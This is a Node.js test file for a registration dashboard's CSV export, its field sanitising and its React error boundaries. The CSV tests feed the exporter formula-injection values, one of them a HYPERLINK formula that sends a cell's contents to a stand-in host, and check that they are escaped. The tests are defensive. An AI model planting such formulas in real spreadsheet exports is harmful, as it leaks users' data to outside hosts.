const test = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const path = require('node:path');
const vm = require('node:vm');

const dashboard = fs.readFileSync(path.join(__dirname, '../dashboard.html'), 'utf8');
const script = dashboard.match(/<script type="text\/babel">([\s\S]*?)<\/script>/)[1];
const siteTab = script.slice(script.indexOf('function SiteTab('), script.indexOf('/* ========== TOTAL COST'));
const chaseList = script.slice(script.indexOf('function ChaseList('), script.indexOf('function SiteTab('));

function csvOf(rows) {
  // downloadCSV with any one-line helpers declared just above it
  const fn = script.match(/(?:const \w+ = [^\n]*\n\s*)*function downloadCSV\(filename, rows\) \{[\s\S]*?\n    \}/);
  assert.ok(fn, 'dashboard has downloadCSV(filename, rows)');
  const out = {};
  const sandbox = {
    Blob: class { constructor(parts) { out.csv = parts.join(''); } },
    URL: { createObjectURL: () => 'blob:x' },
    document: { createElement: () => ({ click() { out.clicked = true; } }) },
  };
  vm.createContext(sandbox);
  vm.runInContext(fn[0] + '\nthis.downloadCSV = downloadCSV;', sandbox);
  sandbox.downloadCSV('x.csv', rows);
  assert.equal(out.clicked, true);
  return out.csv;
}

test('D2: CSV export neutralises cells Excel would run as formulas', () => {
  const csv = csvOf([['=HYPERLINK("http://x/?"&D2,"Open")', '+1', '-2', '@SUM(A1)', '\tx', '\rx']]);
  assert.equal(csv, [
    '"\'=HYPERLINK(""http://x/?""&D2,""Open"")"', '"\'+1"', '"\'-2"', '"\'@SUM(A1)"', '"\'\tx"', '"\'\rx"',
  ].join(','));
});

test('D2: CSV export leaves ordinary text, numbers and empties as they were', () => {
  const csv = csvOf([['Ann Smith', 'a@b.com', 150, -3, 0, null, undefined, '', 'Fri 28 → Sun 30', 'Mr "Ed"']]);
  assert.equal(csv, '"Ann Smith","a@b.com","150","-3","0","","","","Fri 28 → Sun 30","Mr ""Ed"""');
});

test('D2: a non-string value that reads as a formula is neutralised too', () => {
  assert.equal(csvOf([[['=cmd'], { toString: () => '+x' }]]), '"\'=cmd","\'+x"');
});

test('D2: an error boundary class exists and renders nothing when it fails', () => {
  const cls = script.match(/class (\w+) extends React\.Component \{[\s\S]*?\n    \}/);
  assert.ok(cls, 'dashboard declares an error boundary class');
  assert.match(cls[0], /static getDerivedStateFromError\(/);
  assert.match(cls[0], /render\(\) \{ return this\.state\.\w+ \? null : this\.props\.children; \}/);
});

test('D2: registration fields reach JSX as strings', () => {
  const row = siteTab.slice(siteTab.indexOf('{regs.map(r => {'));
  for (const raw of ['>{r.name}', '>{r.email}', '>{r.address}</div>', '{r.phone || "—"}']) {
    assert.ok(!row.includes(raw), raw + ' is rendered without String()');
  }
  assert.match(row, /\{String\(r\.name\)\}/);
  assert.match(row, /\{String\(r\.email\)\}/);
  assert.match(row, /\{String\(r\.address\)\}/);
  assert.match(row, /\{String\(r\.phone \|\| "—"\)\}/);
  assert.match(row, /\[String\(r\.intent \|\| "—"\), P\.txtL, P\.stoneP\]/);
  assert.match(row, /\{"\+ " \+ p\.name\}/, 'partner name is already a trimmed string from regPartner');
  assert.match(chaseList, /\{String\(x\.name\)\}/, 'ChaseList names reach JSX as strings');
});

// Review findings: a malformed field must not throw in SiteTab's own body, where no boundary below it can catch the error
const POISON = { toString: 1 };
const scriptLF = script.replace(/\r\n/g, '\n'), siteTabLF = siteTab.replace(/\r\n/g, '\n'); // the checkout may use CRLF
function helpers() {
  const pick = re => { const m = scriptLF.match(re); assert.ok(m, 'dashboard has ' + re); return m[0]; };
  const clean = scriptLF.match(/\n    const keepTyped = [\s\S]*?\n    const cleanRegistration = [\s\S]*?\n    \};/);
  assert.ok(clean, 'dashboard has keepTyped ... cleanRegistration');
  return [pick(/const safeArr = [^\n]*/), pick(/const safeObj = [^\n]*/), clean[0],
    pick(/const regPartner = [^\n]*/), pick(/const regHeads = [^\n]*/), pick(/const FEE = [^\n]*/)].join('\n');
}
function runSiteTabBody(props) {
  // SiteTab up to its JSX return is plain JavaScript, so it runs here with the same helpers
  const body = siteTabLF.slice(0, siteTabLF.indexOf('\n      return (\n'));
  const sandbox = { React: {}, P: new Proxy({}, { get: (_, k) => String(k) }), useState: v => [v, () => {}], db: {}, firebase: {}, window: {} };
  vm.createContext(sandbox);
  vm.runInContext(helpers() + '\n' + body + '\n  return { regs, people, matchedName, regByName, toApprove, paidHeads, comingRegs, travelLine }; }\n'
    + 'this.SiteTab = SiteTab; this.cleanRegistration = cleanRegistration;', sandbox);
  return { out: sandbox.SiteTab(props), cleanRegistration: sandbox.cleanRegistration };
}

test('D2 review: registrations keep each field only with the type the dashboard expects', () => {
  const { cleanRegistration } = runSiteTabBody({ registrations: {} });
  const r = cleanRegistration({
    name: 'Ann', email: 'a@b.c', intent: 'yes', phone: POISON, address: ['x'], diet: { x: 1 }, access: 'Step-free',
    createdAt: POISON, paymentSent: true, junk: POISON,
    partner: { name: 'Bo', intent: 'yes', diet: POISON, access: 'Chair' },
    travel: { home: 'MAN', into: 'PSA', arriveDay: POISON, flightIn: { toString: 1 }, flightOut: 'FR1' },
  });
  assert.deepEqual(JSON.parse(JSON.stringify(r)), {
    name: 'Ann', email: 'a@b.c', intent: 'yes', access: 'Step-free', paymentSent: true,
    partner: { name: 'Bo', intent: 'yes', access: 'Chair' }, travel: { home: 'MAN', into: 'PSA', flightOut: 'FR1' },
  });
  assert.deepEqual(JSON.parse(JSON.stringify(cleanRegistration({ createdAt: 5, paymentSent: 7, partner: 'x', travel: [1] }))), { createdAt: 5, paymentSent: 7 });
  assert.deepEqual(JSON.parse(JSON.stringify(cleanRegistration(POISON))), {});
});

test('D2 review: SiteTab\'s own body survives a name or createdAt whose toString is not a function', () => {
  const registrations = {
    u1: { name: POISON, email: 'a@b.c', intent: 'yes' },
    u2: { name: 'Cal', email: 'c@d.e', intent: 'yes', createdAt: POISON, travel: { home: 'OTHER', homeOther: POISON, flightIn: 'FR2' } },
    u3: { name: 'Dee', email: 'd@e.f', intent: 'maybe', createdAt: 10, partner: { name: 'Eve', intent: POISON, diet: POISON } },
    u4: POISON,
  };
  const { out } = runSiteTabBody({ registrations, guests: [{ name: 'Dee' }], payments: { u3: { paid: true, heads: POISON } }, approved: {} });
  assert.deepEqual(Array.from(out.regs, r => r.name), ['Dee', 'Cal']);
  assert.deepEqual(Array.from(out.people, x => x.name), ['Dee', 'Eve', 'Cal']);
  assert.equal(out.people.filter(x => !out.matchedName(x.name)).length, 2);
  assert.equal(out.travelLine(out.regs[1]), 'other · in FR2');
});

test('D2 review: a boundary around SiteTab keeps the rest of the dashboard if its body throws', () => {
  assert.match(scriptLF, /\{tab === "site" && <RegistrationsGuard resetKey=\{registrations\}><SiteTab [^\n]*\/><\/RegistrationsGuard>\}/);
});

test('D2 review: one bad row hides only itself; the reveal switch, Invitations, bank details and the CSV button stay outside any guard', () => {
  const ret = siteTabLF.slice(siteTabLF.indexOf('\n      return (\n'));
  assert.equal((ret.match(/<RegistrationsGuard[ >]/g) || []).length, 2, 'one guard for the chase list, one per registration row');
  assert.match(ret, /<RegistrationsGuard resetKey=\{registrations\}><ChaseList [^\n]*\/><\/RegistrationsGuard>/);
  assert.match(ret, /\{regs\.map\(r => \{[\s\S]*?return \(\n\s*<RegistrationsGuard key=\{r\._uid\} resetKey=\{safeObj\(registrations, \{\}\)\[r\._uid\]\}>\n[\s\S]*?<\/RegistrationsGuard>\n\s*\);\n\s*\}\)\}/);
  const csv = ret.indexOf('downloadCSV("site-registrations.csv"'), bank = ret.indexOf('<BankDetails '), empty = ret.indexOf('Nobody has registered yet');
  const reveal = ret.indexOf('Full site is'), invites = ret.indexOf('<InvitationsPanel ');
  for (const at of [csv, bank, empty, reveal, invites]) {
    assert.ok(at > 0);
    const before = ret.slice(0, at);
    assert.equal((before.match(/<RegistrationsGuard[ >]/g) || []).length, (before.match(/<\/RegistrationsGuard>/g) || []).length, 'not inside a guard');
  }
});

test('D2 review: the guard tries again once the record it guards changes', () => {
  const cls = scriptLF.match(/class RegistrationsGuard extends React\.Component \{[\s\S]*?\n    \}/)[0];
  const sandbox = { React: { Component: class { constructor(props) { this.props = props; } } } };
  vm.createContext(sandbox);
  vm.runInContext(cls + '\nthis.G = RegistrationsGuard;', sandbox);
  const G = sandbox.G, a = {}, b = {};
  let state = new G({ resetKey: a, children: 'kids' }).state;
  state = { ...state, ...G.getDerivedStateFromError(new Error('x')) };
  assert.equal(G.getDerivedStateFromProps({ resetKey: a }, state), null, 'same record: stays hidden');
  const next = { ...state, ...G.getDerivedStateFromProps({ resetKey: b }, state) };
  assert.equal(next.failed, false, 'new record: renders again');
  const g = new G({ resetKey: b, children: 'kids' }); g.state = next;
  assert.equal(g.render(), 'kids');
});
